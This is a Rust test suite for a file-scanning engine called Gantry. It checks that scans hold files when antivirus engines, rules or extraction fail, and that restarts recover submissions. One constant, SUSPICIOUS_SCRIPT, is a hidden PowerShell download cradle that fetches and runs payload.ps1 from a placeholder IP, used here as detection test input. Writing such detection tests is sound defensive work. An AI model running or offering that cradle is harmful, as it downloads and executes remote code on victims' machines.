//! Release scans must fail closed, and restarts must not strand accepted submissions.

use std::io::{Cursor, Write};
use std::path::Path;
use std::sync::Arc;
use std::time::Duration;

use flate2::{write::GzEncoder, Compression};
use gantry_core::{
    EngineRunStatus, GantryEngine, IngressOptions, ReleaseScan, ReleaseScanRequest, ScanScope,
};
use gantry_markings::ClassificationEngine;
use gantry_models::{Submission, SubmissionParams, SubmissionState};
use gantry_services::{ClamAvService, MetaDefenderCoreService, MicrosoftDefenderService};
use gantry_store::{BlobStore, Storage};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpListener;
use zip::write::SimpleFileOptions;
use zip::ZipWriter;

const EICAR: &[u8] = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";

/// Scores as malicious without tripping antivirus on the machine running the tests, which can
/// block Gantry from reading an EICAR file back from disk.
const SUSPICIOUS_SCRIPT: &[u8] = b"powershell.exe -NoProfile -WindowStyle Hidden\n\
    $wc = New-Object System.Net.WebClient\n\
    Invoke-Expression ($wc.DownloadString('http://198.51.100.42/payload.ps1'))\n";

fn open_engine(dir: &Path) -> GantryEngine {
    let storage = Storage::open(dir, ClassificationEngine::default()).expect("storage");
    let engine = GantryEngine::with_defaults(storage);
    engine.bootstrap().expect("bootstrap");
    // These tests are about something else than the antivirus.
    let nobody = gantry_store::WithoutAntivirus::new("test", "no antivirus here");
    engine.db().set_without_antivirus(Some(&nobody)).unwrap();
    engine
}

async fn scan(engine: &GantryEngine, name: &str, bytes: &[u8], class: &str) -> ReleaseScan {
    engine
        .scan_for_release(ReleaseScanRequest {
            bytes: bytes.to_vec(),
            filename: name.to_string(),
            source: "test".to_string(),
            classification: class.to_string(),
            actor: "test-gateway".to_string(),
            clearance: None,
            scope: ScanScope::LocalOnly,
            timeout_secs: 30,
        })
        .await
}

#[tokio::test]
async fn ending_acceptance_stops_a_release_that_depended_on_it() {
    let dir = tempfile::tempdir().unwrap();
    let engine = open_engine(dir.path());
    let mut file = scan(&engine, "note.txt", b"Hello", "TLP:CLEAR").await;
    assert!(file.complete && file.relied_on_acceptance);
    let received = file.contents[0].sha256.clone();
    let mut copy_only = ReleaseScan::not_run("test");
    copy_only.complete = true;
    copy_only.hold_reason = None;
    copy_only.cleared = true;
    let like = ReleaseScanRequest {
        bytes: b"Before".to_vec(),
        filename: "note.txt".into(),
        source: "test".into(),
        classification: "TLP:CLEAR".into(),
        actor: "test".into(),
        clearance: None,
        scope: ScanScope::LocalOnly,
        timeout_secs: 30,
    };
    engine
        .scan_copy(&mut copy_only, Some(b"After"), 500, &like)
        .await;
    assert!(copy_only.complete && copy_only.relied_on_acceptance);
    engine.db().set_without_antivirus(None).unwrap();
    for scan in [&mut file, &mut copy_only] {
        engine.hold_if_listed_since(scan, &received, None);
        assert!(!scan.complete && scan.lacks_antivirus);
        assert_eq!(scan.hold_reason.as_deref(), Some(gantry_core::NO_ANTIVIRUS));
    }
}

fn status_of(scan: &ReleaseScan, engine: &str) -> EngineRunStatus {
    scan.engines
        .iter()
        .find(|e| e.name == engine)
        .unwrap_or_else(|| panic!("{engine} missing from {:?}", scan.engines))
        .status
}

/// A clamd that answers every INSTREAM scan with "OK".
async fn start_clean_clamd() -> String {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap().to_string();
    tokio::spawn(async move {
        while let Ok((mut sock, _)) = listener.accept().await {
            tokio::spawn(async move {
                let mut command = [0u8; 10];
                sock.read_exact(&mut command).await.unwrap();
                assert_eq!(&command, b"zINSTREAM\0");
                loop {
                    let len = sock.read_u32().await.unwrap() as usize;
                    if len == 0 {
                        break;
                    }
                    let mut chunk = vec![0u8; len];
                    sock.read_exact(&mut chunk).await.unwrap();
                }
                sock.write_all(b"stream: OK\0").await.unwrap();
            });
        }
    });
    addr
}

#[tokio::test]
async fn unreachable_antivirus_holds_the_file_and_is_never_reused_as_clean() {
    let dir = tempfile::tempdir().unwrap();
    let engine = open_engine(dir.path());
    let body = b"quarterly figures attached";

    // Unconfigured antivirus is not expected to run, so the built-in engines are enough.
    let unconfigured = scan(&engine, "q3.txt", body, "TLP:CLEAR").await;
    assert_eq!(unconfigured.hold_reason, None, "{unconfigured:?}");
    assert_eq!(
        status_of(&unconfigured, "ClamAV"),
        EngineRunStatus::NotConfigured
    );
    assert_eq!(
        unconfigured.completed_engines(),
        ["SafelistBadlist", "YaraScanner"]
    );

    // An ordinary submission stores results that could later be served from cache.
    engine
        .submit_files_and_wait(
            vec![("q3.txt".to_string(), body.to_vec())],
            SubmissionParams::default(),
            "admin",
        )
        .await
        .unwrap();

    engine
        .registry()
        .register_native(Arc::new(ClamAvService::with_addr("127.0.0.1:1")));
    let down = scan(&engine, "q3.txt", body, "TLP:CLEAR").await;
    assert!(!down.complete);
    assert!(down.retryable);
    assert_eq!(status_of(&down, "ClamAV"), EngineRunStatus::Failed);
    assert!(down
        .hold_reason
        .unwrap()
        .contains("ClamAV did not complete"));

    let addr = start_clean_clamd().await;
    engine
        .registry()
        .register_native(Arc::new(ClamAvService::with_addr(addr)));
    let up = scan(&engine, "q3.txt", body, "TLP:CLEAR").await;
    assert_eq!(up.hold_reason, None, "{up:?}");
    assert_eq!(status_of(&up, "ClamAV"), EngineRunStatus::Completed);

    // A remote daemon may not receive restricted files, which leaves them unscanned by it.
    engine
        .registry()
        .register_native(Arc::new(ClamAvService::with_addr("9.9.9.9:3310")));
    let withheld = scan(&engine, "q3.txt", body, "TLP:RED").await;
    assert_eq!(status_of(&withheld, "ClamAV"), EngineRunStatus::Withheld);
    assert!(withheld.hold_reason.is_some());
    assert!(!withheld.retryable, "retrying cannot change the policy");
}

#[tokio::test]
async fn antivirus_outage_is_a_failed_scan_in_both_modes() {
    let dir = tempfile::tempdir().unwrap();
    let engine = open_engine(dir.path());
    for fail_closed in [false, true] {
        engine
            .registry()
            .register_native(Arc::new(MicrosoftDefenderService::with_config(
                "/nonexistent/mdatp",
                fail_closed,
                None,
            )));
        let down = scan(&engine, "q3.txt", b"figures", "TLP:CLEAR").await;
        assert_eq!(
            status_of(&down, "MicrosoftDefender"),
            EngineRunStatus::Failed,
            "fail_closed={fail_closed}"
        );
        assert!(down.retryable && down.hold_reason.is_some());
    }
    engine
        .registry()
        .register_native(Arc::new(MicrosoftDefenderService::new()));

    for fail_closed in [false, true] {
        let clam = ClamAvService::with_addr_fail_closed("127.0.0.1:1", fail_closed);
        engine.registry().register_native(Arc::new(clam));
        let down = scan(&engine, "q3.txt", b"figures", "TLP:CLEAR").await;
        assert_eq!(status_of(&down, "ClamAV"), EngineRunStatus::Failed);
        assert!(down.retryable && down.hold_reason.is_some());
    }
    engine
        .registry()
        .register_native(Arc::new(ClamAvService::new()));

    let up = scan(&engine, "q3.txt", b"figures", "TLP:CLEAR").await;
    assert_eq!(up.hold_reason, None, "{up:?}");
    for name in ["MetaDefenderCore", "IcapMultiAv"] {
        assert_eq!(status_of(&up, name), EngineRunStatus::NotConfigured);
    }
    for fail_closed in [false, true] {
        let url = "http://127.0.0.1:1";
        let core = MetaDefenderCoreService::with_config(url, None, None, 1, fail_closed);
        engine.registry().register_native(Arc::new(core));
        let mut icap = engine.db().get_service("IcapMultiAv").unwrap().unwrap();
        icap.config.insert(
            "endpoints".to_string(),
            "a=icap://127.0.0.1:1/avscan".into(),
        );
        icap.config
            .insert("fail_closed".to_string(), fail_closed.into());
        engine.db().put_service(&icap).unwrap();
        let down = scan(&engine, "q3.txt", b"figures", "TLP:CLEAR").await;
        for name in ["MetaDefenderCore", "IcapMultiAv"] {
            assert_eq!(
                status_of(&down, name),
                EngineRunStatus::Failed,
                "{name} fail_closed={fail_closed}"
            );
        }
        assert!(down.retryable && down.hold_reason.is_some());
    }
}

/// Answers nothing on the files inside an archive, in the mode that reports this as a result.
#[tokio::test]
async fn an_outage_on_a_file_inside_an_archive_is_worth_retrying() {
    use gantry_services::{GantryService, ServiceOutput, ServiceRequest};

    struct FailsOnMembers(ClamAvService);
    #[async_trait::async_trait]
    impl GantryService for FailsOnMembers {
        fn spec(&self) -> gantry_models::ServiceSpec {
            self.0.spec()
        }
        fn scan_engine(
            &self,
            classification: &str,
            settings: &std::collections::BTreeMap<String, serde_json::Value>,
        ) -> Option<gantry_services::ScanEngineAvailability> {
            self.0.scan_engine(classification, settings)
        }
        async fn execute(&self, req: &ServiceRequest) -> anyhow::Result<ServiceOutput> {
            if req.depth == 0 {
                return Ok(ServiceOutput::default());
            }
            self.0.execute(req).await
        }
    }

    let dir = tempfile::tempdir().unwrap();
    let engine = open_engine(dir.path());
    let clam = ClamAvService::with_addr_fail_closed("127.0.0.1:1", true);
    engine
        .registry()
        .register_native(Arc::new(FailsOnMembers(clam)));
    let mut zip = ZipWriter::new(Cursor::new(Vec::new()));
    zip.start_file("a.txt", SimpleFileOptions::default())
        .unwrap();
    zip.write_all(b"figures").unwrap();
    let zip = zip.finish().unwrap().into_inner();
    let down = scan(&engine, "a.zip", &zip, "TLP:CLEAR").await;
    assert_eq!(status_of(&down, "ClamAV"), EngineRunStatus::Failed);
    assert!(down.retryable && down.hold_reason.is_some(), "{down:?}");
}

/// The badlist is asked at the beginning of a scan, and a scan can take minutes.
#[tokio::test]
async fn a_file_that_is_listed_while_it_is_scanned_is_held() {
    use gantry_services::{GantryService, ServiceOutput, ServiceRequest};

    /// Meanwhile, a feed lists the file in the archive.
    struct Listing(ClamAvService, Arc<gantry_store::Datastore>);
    #[async_trait::async_trait]
    impl GantryService for Listing {
        fn spec(&self) -> gantry_models::ServiceSpec {
            self.0.spec()
        }
        async fn execute(&self, req: &ServiceRequest) -> anyhow::Result<ServiceOutput> {
            if req.depth > 0 {
                let now = chrono::Utc::now();
                let md5 = "7d1cf8b4a1d0f3f3f0dbe0bd9e1c6c2a";
                let hash = if req.file_name.contains('a') {
                    req.file_info.md5.as_str()
                } else {
                    md5
                };
                self.1
                    .put_badlist(&serde_json::from_value(serde_json::json!({
                        "id": "new", "type": "file", "classification": "TLP:CLEAR", "enabled": true,
                        "hashes": { "md5": hash }, "added": now, "updated": now,
                    }))?)?;
            }
            Ok(ServiceOutput::default())
        }
    }

    for (name, is_held) in [("a.txt", true), ("b.txt", false)] {
        let dir = tempfile::tempdir().unwrap();
        let engine = open_engine(dir.path());
        let clam = ClamAvService::with_addr("127.0.0.1:1");
        let listing = Listing(clam, engine.db().clone());
        engine.registry().register_native(Arc::new(listing));
        let mut zip = ZipWriter::new(Cursor::new(Vec::new()));
        zip.start_file(name, SimpleFileOptions::default()).unwrap();
        zip.write_all(b"figures").unwrap();
        let zip = zip.finish().unwrap().into_inner();
        let done = scan(&engine, "pack.zip", &zip, "TLP:CLEAR").await;
        assert_eq!(done.known_malware, is_held, "{done:?}");
        assert_eq!(done.malware.len(), usize::from(is_held));
        let why = done.hold_reason.unwrap_or_default();
        assert_eq!(why.contains("got on the badlist"), is_held, "{why}");
    }
}

/// Cleaning takes time after the scan, and that is when a feed can list the file or its copy.
#[tokio::test]
async fn a_file_that_is_listed_before_it_goes_out_is_held() {
    let dir = tempfile::tempdir().unwrap();
    let engine = open_engine(dir.path());
    let mut done = scan(&engine, "q3.txt", b"figures", "TLP:CLEAR").await;
    let copy = "ab".repeat(32);
    let received = done.contents[0].sha256.clone();
    engine.hold_if_listed_since(&mut done, &received, Some(&copy));
    assert_eq!(done.hold_reason, None);
    let now = chrono::Utc::now();
    let entry = serde_json::json!({
        "id": "new", "type": "file", "classification": "TLP:CLEAR", "enabled": true,
        "hashes": { "sha256": copy }, "added": now, "updated": now,
    });
    let entry = serde_json::from_value(entry).unwrap();
    engine.db().put_badlist(&entry).unwrap();
    engine.hold_if_listed_since(&mut done, &received, None);
    assert_eq!(done.hold_reason, None, "that is another file");
    let clean = done.clone();
    engine.hold_if_listed_since(&mut done, &received, Some(&copy));
    assert!(done.hold_reason.is_some() && done.known_malware);
    assert_eq!(done.malware, std::slice::from_ref(&copy));

    // It came in a locked file, which was listed long ago. The scan saw only what was in it.
    let mut later = clean;
    later.started = Some(chrono::Utc::now() + chrono::Duration::hours(1));
    engine.hold_if_listed_since(&mut later, &copy, None);
    assert_eq!(later.malware, [copy]);
}

/// Everything here once let a file through with part of the checking left out.
#[tokio::test]
async fn a_check_that_did_not_happen_holds_the_file() {
    let dir = tempfile::tempdir().unwrap();
    let engine = open_engine(dir.path());
    let clean = scan(&engine, "q3.txt", b"figures", "TLP:CLEAR").await;
    assert_eq!(clean.hold_reason, None, "{clean:?}");

    // A deployed rule that can never match, stored before Gantry refused those.
    let mut rule = engine.db().get_deployed_signatures(None).unwrap().remove(0);
    rule.id = "broken".to_string();
    rule.name = "broken".to_string();
    rule.data = "rule broken { strings: $x = /[/ condition: $x }".to_string();
    engine.db().put_signature(&rule).unwrap();
    let held = scan(&engine, "q3.txt", b"figures", "TLP:CLEAR").await;
    assert_eq!(status_of(&held, "YaraScanner"), EngineRunStatus::Incomplete);
    assert!(!held.retryable, "trying again cannot repair the rule");
    let reason = held.hold_reason.unwrap();
    assert!(reason.contains("rule 'broken'"), "{reason}");
    engine.db().delete_signature("broken").unwrap();

    // Files on their way out are not sent to external workers.
    let mut worker = engine.db().get_service("ClamAV").unwrap().unwrap();
    worker.name = "PartnerAv".to_string();
    worker.is_external = true;
    engine.db().put_service(&worker).unwrap();
    let held = scan(&engine, "q3.txt", b"figures", "TLP:CLEAR").await;
    assert_eq!(status_of(&held, "PartnerAv"), EngineRunStatus::NotRun);
    assert!(!held.retryable);
    assert!(held.hold_reason.unwrap().contains("PartnerAv"));
    worker.enabled = false;
    engine.db().put_service(&worker).unwrap();
    let clean = scan(&engine, "q3.txt", b"figures", "TLP:CLEAR").await;
    assert_eq!(clean.hold_reason, None, "{clean:?}");
}

#[tokio::test]
async fn detections_uninspectable_contents_and_missing_engines_are_reported() {
    let dir = tempfile::tempdir().unwrap();
    let engine = open_engine(dir.path());

    let eicar = scan(&engine, "test.com", EICAR, "TLP:CLEAR").await;
    assert_eq!(eicar.hold_reason, None);
    assert!(eicar.started.is_some());
    assert_eq!(eicar.points.len(), 1);
    assert!(eicar.score >= 500, "{eicar:?}");

    let empty = scan(&engine, "empty.txt", b"", "TLP:CLEAR").await;
    assert_eq!(empty.hold_reason, None, "{empty:?}");

    // Malware nested deeper than Gantry unpacks must not come back as a low-scoring pass.
    let mut nested = EICAR.to_vec();
    for _ in 0..14 {
        let mut gz = GzEncoder::new(Vec::new(), Compression::default());
        gz.write_all(&nested).unwrap();
        nested = gz.finish().unwrap();
    }
    let deep = scan(&engine, "deep.bin.gz", &nested, "TLP:CLEAR").await;
    assert!(deep.score < 500, "only the depth limit protects here");
    assert!(!deep.complete, "{deep:?}");
    assert!(!deep.retryable, "the file is the problem, not the engine");
    assert!(deep.hold_reason.unwrap().contains("nesting"));

    // More files than the extractor's everyday limit are all scanned, including the last one.
    let mut zip = ZipWriter::new(Cursor::new(Vec::new()));
    for i in 0..120 {
        zip.start_file(format!("{i}.txt"), SimpleFileOptions::default())
            .unwrap();
        write!(zip, "file number {i}").unwrap();
    }
    zip.start_file("last.com", SimpleFileOptions::default())
        .unwrap();
    zip.write_all(EICAR).unwrap();
    let many = zip.finish().unwrap().into_inner();
    let wide = scan(&engine, "many.zip", &many, "TLP:CLEAR").await;
    assert_eq!(wide.hold_reason, None, "{wide:?}");
    assert!(wide.score >= 500, "{wide:?}");

    // Unopenable archives must not count as scanned, even where CDR is turned off.
    let sevenzip = scan(
        &engine,
        "a.7z",
        b"7z\xBC\xAF\x27\x1C\x00\x04rest",
        "TLP:CLEAR",
    )
    .await;
    assert!(sevenzip.hold_reason.unwrap().contains("could not be read"));

    let mut yara = engine.db().get_service("YaraScanner").unwrap().unwrap();
    yara.enabled = false;
    engine.db().put_service(&yara).unwrap();
    let no_engine = scan(&engine, "note.txt", b"hello", "TLP:CLEAR").await;
    assert_eq!(
        status_of(&no_engine, "YaraScanner"),
        EngineRunStatus::Disabled
    );
    let why = |scan: gantry_core::ReleaseScan| {
        assert!(!scan.complete, "{scan:?}");
        scan.hold_reason.unwrap()
    };
    assert!(why(no_engine).contains("no signatures"));
    yara.enabled = true;
    engine.db().put_service(&yara).unwrap();
    assert!(
        scan(&engine, "note.txt", b"hello", "TLP:CLEAR")
            .await
            .complete
    );

    // Rules that somebody wrote are no antivirus, unless an administrator has said that they will do.
    let accepted = engine.db().without_antivirus().unwrap();
    engine.db().set_without_antivirus(None).unwrap();
    let nobody = scan(&engine, "note.txt", b"hello", "TLP:CLEAR").await;
    assert!(why(nobody).contains(gantry_core::NO_ANTIVIRUS));
    engine
        .db()
        .set_without_antivirus(accepted.as_ref())
        .unwrap();

    // Nobody looks into a file that is not unpacked.
    let mut extract = engine.db().get_service("Extract").unwrap().unwrap();
    extract.enabled = false;
    engine.db().put_service(&extract).unwrap();
    let packed = scan(&engine, "many.zip", &many, "TLP:CLEAR").await;
    assert!(why(packed).contains("is turned off"));

    // The analysis API reports the same evidence.
    let event = engine
        .scan_ingress(b"hello".to_vec(), IngressOptions::default(), "")
        .await
        .unwrap();
    assert!(!event.scan.complete);
}

fn reopen_as_interrupted(engine: &GantryEngine, sub: &Submission, attempts: Option<u32>) {
    let mut interrupted = sub.clone();
    interrupted.state = SubmissionState::Submitted;
    interrupted.times.completed = None;
    interrupted.results.clear();
    interrupted.max_score = 0;
    if let Some(n) = attempts {
        interrupted
            .metadata
            .insert("gantry.recovery_attempts".to_string(), n.to_string());
    }
    engine.db().put_submission(&interrupted).unwrap();
}

async fn wait_until_finished(engine: &GantryEngine, sid: &str) -> Submission {
    for _ in 0..400 {
        let sub = engine.db().get_submission(sid).unwrap().unwrap();
        if sub.state != SubmissionState::Submitted {
            return sub;
        }
        tokio::time::sleep(Duration::from_millis(25)).await;
    }
    panic!("submission {sid} was never finished");
}

#[tokio::test]
async fn restart_resumes_interrupted_submissions_and_fails_unrecoverable_ones() {
    let dir = tempfile::tempdir().unwrap();
    let (resumable, missing, crashing) = {
        let engine = open_engine(dir.path());
        let mut subs = Vec::new();
        for (name, body) in [
            ("stager.ps1", SUSPICIOUS_SCRIPT),
            ("gone.txt", b"file that disappears".as_slice()),
            ("crash.txt", b"file that keeps crashing".as_slice()),
        ] {
            subs.push(
                engine
                    .submit_files_and_wait(
                        vec![(name.to_string(), body.to_vec())],
                        SubmissionParams::default(),
                        "admin",
                    )
                    .await
                    .unwrap(),
            );
        }
        reopen_as_interrupted(&engine, &subs[0], None);
        reopen_as_interrupted(&engine, &subs[1], None);
        reopen_as_interrupted(&engine, &subs[2], Some(3));
        engine
            .filestore()
            .delete(&subs[1].files[0].sha256)
            .await
            .unwrap();
        (
            subs[0].sid.clone(),
            subs[1].sid.clone(),
            subs[2].sid.clone(),
        )
    };

    let engine = open_engine(dir.path());
    let mut live = engine.events().subscribe_live();
    assert_eq!(engine.recover_interrupted_submissions().unwrap(), 3);

    // Someone may start waiting before the submission has been picked up again.
    let done = engine
        .wait_for_submission(&resumable, Duration::from_secs(30))
        .await
        .unwrap();
    assert_eq!(done.state, SubmissionState::Completed);
    assert!(done.max_score >= 500, "resumed work must be analysed again");

    // Neither may finish as "completed, nothing found".
    let gone = wait_until_finished(&engine, &missing).await;
    assert_eq!(gone.state, SubmissionState::Error);
    assert!(gone.metadata["gantry.failure_reason"].contains("no longer stored"));
    let crashed = wait_until_finished(&engine, &crashing).await;
    assert_eq!(crashed.state, SubmissionState::Error);

    let mut pending = std::collections::HashSet::from([missing, crashing]);
    while !pending.is_empty() {
        let event = tokio::time::timeout(Duration::from_secs(5), live.recv())
            .await
            .unwrap()
            .unwrap();
        let gantry_models::LiveEvent::SubmissionCompleted(sub) = &event else {
            continue;
        };
        if !pending.remove(&sub.sid) {
            continue;
        }
        assert_eq!(sub.state, SubmissionState::Error);
        let export = gantry_core::SinkEvent::from_live_event(&event, Some(engine.db())).unwrap();
        assert_eq!(export.submission_id, sub.sid);
        assert_eq!(export.event_type, "submission_failed");
        assert_eq!(export.verdict, "error");
        let ecs = gantry_core::sinks::format_ecs_document(&export);
        assert_eq!(ecs["event"]["outcome"], "failure");
        let cef = gantry_core::sinks::format_cef_line(&export);
        assert!(cef.contains("SUBMISSION_FAILED"));
        assert!(cef.contains("outcome=error"));
    }

    assert_eq!(engine.recover_interrupted_submissions().unwrap(), 0);
}
